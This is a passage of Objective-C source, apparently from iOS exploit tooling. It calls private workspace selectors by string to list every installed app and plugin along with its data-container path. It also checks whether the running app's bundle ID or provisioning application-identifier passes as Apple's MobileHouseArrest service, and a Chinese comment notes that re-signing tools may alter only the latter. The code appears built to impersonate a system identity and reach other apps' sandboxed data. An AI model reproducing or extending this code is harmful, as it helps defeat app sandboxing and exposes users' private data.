    NSMutableString *acc = [NSMutableString string];
    @try {
        id workspace = sendId((id)cls, wsSel);
        if (!workspace) return -3;

        NSArray *apps = nil;
        SEL a1 = NSSelectorFromString(@"allInstalledApplications");
        if ([workspace respondsToSelector:a1]) {
            apps = sendId(workspace, a1);
        }
        if (![apps isKindOfClass:[NSArray class]] || apps.count == 0) {
            SEL a2 = NSSelectorFromString(@"allApplications");
            if ([workspace respondsToSelector:a2]) {
                apps = sendId(workspace, a2);
            }
        }
        if (![apps isKindOfClass:[NSArray class]]) return -4;

        SEL urlSel = NSSelectorFromString(@"dataContainerURL");
        SEL bidSel = NSSelectorFromString(@"bundleIdentifier");
        SEL pluginSel = NSSelectorFromString(@"plugInKitPlugins");

        void (^consider)(id) = ^(id proxy) {
            if (!proxy) return;
            if (![proxy respondsToSelector:urlSel] || ![proxy respondsToSelector:bidSel]) return;
            NSURL *url = sendId(proxy, urlSel);
            NSString *bid = sendId(proxy, bidSel);
            if (![url isKindOfClass:[NSURL class]] || ![bid isKindOfClass:[NSString class]]) return;
            if (url.path.length == 0 || bid.length == 0) return;
            [acc appendFormat:@"%@\t%@\n", url.path, bid];
        };

        for (id app in apps) {
            consider(app);
            if ([app respondsToSelector:pluginSel]) {
                NSArray *plugins = sendId(app, pluginSel);
                if ([plugins isKindOfClass:[NSArray class]]) {
                    for (id plugin in plugins) consider(plugin);
                }
            }
        }
    } @catch (NSException *e) {
        return -5;
    }

    const char *utf8 = acc.UTF8String ?: "";
    size_t n = strlen(utf8) + 1;
    char *buf = malloc(n);
    if (!buf) return -6;
    memcpy(buf, utf8, n);
    if (out) *out = buf; else free(buf);
    return (int)acc.length;
}

const char *MCM27SigningIdentity(void) {
    static char buf[640];
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
    NSString *appid = MCM27AppIDFromProvision();
    snprintf(buf, sizeof(buf), "bundle=%s;appid=%s",
             bid.UTF8String ?: "", appid.length ? appid.UTF8String : "(无描述文件)");
    return buf;
}

bool MCM27HasHouseArrestIdentity(void) {
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
    if ([bid isEqualToString:@"com.apple.mobile.MobileHouseArrest"]) return true;
    // 有些签名工具只改 application-identifier，bundle id 仍是自己的；
    // 只要 appid 尾段是它也算命中。
    NSString *appid = MCM27AppIDFromProvision();
    return [appid hasSuffix:@".com.apple.mobile.MobileHouseArrest"] ||
           [appid isEqualToString:@"com.apple.mobile.MobileHouseArrest"];
}
